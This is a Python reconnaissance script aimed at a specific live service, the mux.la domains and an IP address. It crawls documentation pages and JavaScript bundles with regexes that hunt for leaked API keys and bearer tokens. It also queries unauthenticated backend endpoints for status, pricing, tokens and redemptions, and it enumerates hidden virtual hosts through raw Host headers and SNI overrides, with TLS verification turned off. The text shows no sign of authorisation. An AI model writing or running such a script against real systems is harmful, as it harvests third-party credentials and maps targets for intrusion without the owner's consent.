import json, re, ssl, time, urllib.request, urllib.error, http.client, socket, subprocess

ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
UA = {"User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/126 Safari/537.36"}

def req(url, method="GET", headers=None, body=None, timeout=12):
    h = dict(UA)
    if headers: h.update(headers)
    data = None
    if body is not None:
        if isinstance(body, (dict, list)):
            body = json.dumps(body); h.setdefault("Content-Type", "application/json")
        data = body.encode()
    r = urllib.request.Request(url, data=data, method=method, headers=h)
    try:
        op = urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx))
        resp = op.open(r, timeout=timeout)
        return resp.status, dict(resp.headers), resp.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read()
    except Exception as e:
        return 0, {}, ("ERR:" + repr(e)).encode()

def txt(b): return b.decode("utf-8", "replace")
def out(*a): print(*a, flush=True)
def title_of(s):
    m = re.search(r"<title[^>]*>(.*?)</title>", s, re.S | re.I)
    return m.group(1).strip()[:120] if m else ""

# ---------- S1: full hashmap + all doc pages ----------
out("=== B1 DOCS FULL ===")
st, hd, b = req("https://docs.mux.la/hashmap.json")
hm = {}
try:
    hm = json.loads(txt(b))
except Exception as e:
    out("hashmap parse err", e, txt(b)[:500])
out("HASHMAP_KEYS:", json.dumps(sorted(hm.keys())))
out("HASHMAP_RAW:", txt(b)[:2500])

KEYRE = re.compile(r"(sk-[A-Za-z0-9_\-]{8,}|AIza[0-9A-Za-z_\-]{10,}|AQ\.[A-Za-z0-9_\-]{6,}|eyJ[A-Za-z0-9_\-\.]{20,}|xai-[A-Za-z0-9]{8,}|vks_[A-Za-z0-9]{6,}|GOCSPX-[A-Za-z0-9_\-]{6,}|Bearer\s+[A-Za-z0-9_\-\.]{12,})")
seen = set()
for k in sorted(hm.keys()):
    base = k[:-3] if k.endswith(".md") else k
    cands = ["/" + base.replace("_", "/"), "/" + base]
    for r in cands:
        if r in seen: continue
        st, hd, b = req("https://docs.mux.la" + r)
        if st == 200 and "<html" in txt(b).lower()[:400].lower():
            seen.add(r)
            s = txt(b)
            t = re.sub(r"<script[\s\S]*?</script>|<style[\s\S]*?</style>", " ", s)
            t = re.sub(r"<[^>]+>", " ", t); t = re.sub(r"\s+", " ", t).strip()
            # cut off nav sidebar boilerplate: take text after '本页目录' if present
            idx = t.find("本页目录")
            tt = t[idx:] if idx > 0 else t
            out("DOCPAGE", k, "->", r, "|", st, "| len", len(s), "| title", title_of(s))
            out("  TXT:", tt[:2600])
            ks = KEYRE.findall(s)
            if ks: out("  KEYS:", json.dumps(ks)[:1200])
            for m in re.finditer(r'https?://[A-Za-z0-9\.\-/]+', s):
                u = m.group(0)
                if "docs.mux.la" not in u and "mux.la" not in u[:50]:
                    pass
            urls = sorted(set(re.findall(r"https?://[A-Za-z0-9\.\-]+(?:/[A-Za-z0-9\.\-_/]*)?", s)))
            out("  URLS:", json.dumps(urls)[:800])
            break
    time.sleep(0.2)

# app js + chunk grep
for a in ["/assets/app.C1qYRme3.js", "/assets/chunks/theme.Bvor2Gh-.js"]:
    st, hd, b = req("https://docs.mux.la" + a)
    s = txt(b)
    out("ASSET", a, st, len(s))
    for m in re.finditer(r"[^\"'\n]{0,50}(sk-[A-Za-z0-9_\-]{8,}|AIza[0-9A-Za-z_\-]{10,}|vks_[A-Za-z0-9]{6,}|mux\.la[^\"'\n]{0,40}|api[_-]?key[^\"'\n]{0,50})", s):
        out("  JS:", m.group(0)[:200])

# ---------- S2: bak.mux.la deeper ----------
out("=== B2 BAK ===")
st, hd, b = req("https://bak.mux.la/api/status")
s = txt(b)
out("STATUS len", len(s), "| first 3000:", s[:3000])
try:
    j = json.loads(s)
    d = j.get("data", {})
    out("STATUS_KEYS:", json.dumps(sorted(d.keys())))
    for k in ["version", "system_name", "server_address", "logo", "footer_html", "announcements", "faq", "system_info"]:
        if k in d: out("  ", k, "=", str(d[k])[:400])
except Exception as e:
    out("status parse err", e)

st, hd, b = req("https://bak.mux.la/api/pricing")
s = txt(b)
out("PRICING len", len(s))
try:
    j = json.loads(s)
    groups = {}
    for m in j.get("data", []):
        for g in (m.get("enable_groups") or ["?"]):
            groups.setdefault(g, []).append(m.get("model_name"))
    for g, ms in sorted(groups.items()):
        out("GROUP", g, "| models", len(ms), "|", ",".join(sorted(ms))[:400])
    out("auto_groups", json.dumps(j.get("auto_groups")))
except Exception as e:
    out("pricing parse err", e, s[:300])

st, hd, b = req("https://bak.mux.la/")
s = txt(b)
out("BAK ROOT html scripts:", json.dumps(re.findall(r'(?:src|href)="([^"]+)"', s))[:800])
for a in re.findall(r'src="([^"]+\.js[^"]*)"', s)[:6]:
    u = a if a.startswith("http") else "https://bak.mux.la" + (a if a.startswith("/") else "/" + a)
    st2, hd2, b2 = req(u)
    out("BAK JS", a, st2, len(b2), "| sk-hits:", txt(b2).count("sk-"), "| vks:", txt(b2).count("vks_"))

# other unauth endpoints on bak
for p in ["/api/home_page_content", "/api/about", "/api/oauth/github", "/api/oauth/telegram/login", "/api/user/register", "/api/token/", "/api/redemption/"]:
    st, hd, b = req("https://bak.mux.la" + p)
    out("BAK", p, st, "|", txt(b)[:300].replace("\n", " "))

# ---------- S3: 12 vhosts alternate Host/SNI techniques ----------
out("=== B3 VHOSTS ALT ===")
NAMES = ["ark-api.mux.la", "aws.mux.la", "azure.mux.la", "c.mux.la", "canvas.mux.la", "claude.mux.la",
         "muse.mux.la", "or.mux.la", "sg.mux.la", "use1.mux.la", "vision.mux.la", "xai.mux.la"]
def raw_http(host_hdr, path="/", version="HTTP/1.0", port=80):
    try:
        s = socket.create_connection(("47.88.78.218", port), timeout=8)
        payload = f"GET {path} {version}\r\nHost: {host_hdr}\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\n\r\n".encode()
        s.sendall(payload)
        data = b""
        while True:
            try:
                chunk = s.recv(4096)
            except socket.timeout:
                break
            if not chunk: break
            data += chunk
            if len(data) > 20000: break
        s.close()
        return data
    except Exception as e:
        return ("ERR:" + repr(e)).encode()

for h in NAMES:
    d = raw_http(h, "/", "HTTP/1.0")
    out("RAW10", h, "| len", len(d), "|", txt(d)[:180].replace("\r\n", " | ").replace("\n", " "))
    time.sleep(0.3)
for h in NAMES[:4]:
    d = raw_http(h, "/", "HTTP/1.1")
    out("RAW11", h, "| len", len(d), "|", txt(d)[:200].replace("\r\n", " | ").replace("\n", " "))
    time.sleep(0.3)

# TLS SNI override: SNI mux.la (known-good cert) + Host: <vhost>
for h in NAMES:
    try:
        r = subprocess.run(["curl", "-sk", "-m", "10", "--resolve", "mux.la:443:47.88.78.218", "-H", "Host: " + h,
                            "-w", "\\n##%{http_code}|%{size_download}", "https://mux.la/"], capture_output=True, text=True, timeout=15)
        o = r.stdout
        out("SNIOVR", h, "|", o[-200:].replace("\n", " ")[:200], "|", o[:150].replace("\n", " "))
    except Exception as e:
        out("SNIOVR", h, "ERR", repr(e)[:100])
    time.sleep(0.3)

# also SNI with docs.mux.la (another known cert) + Host
for h in NAMES[:6]:
    try:
        r = subprocess.run(["curl", "-sk", "-m", "10", "--resolve", "docs.mux.la:443:47.88.78.218", "-H", "Host: " + h,
                            "-w", "\\n##%{http_code}|%{size_download}", "https://docs.mux.la/"], capture_output=True, text=True, timeout=15)
        o = r.stdout
        out("SNIDOC", h, "|", o[-120:].replace("\n", " ")[:120], "|", o[:120].replace("\n", " "))
    except Exception as e:
        out("SNIDOC", h, "ERR", repr(e)[:100])
    time.sleep(0.3)

out("DONE", time.time())
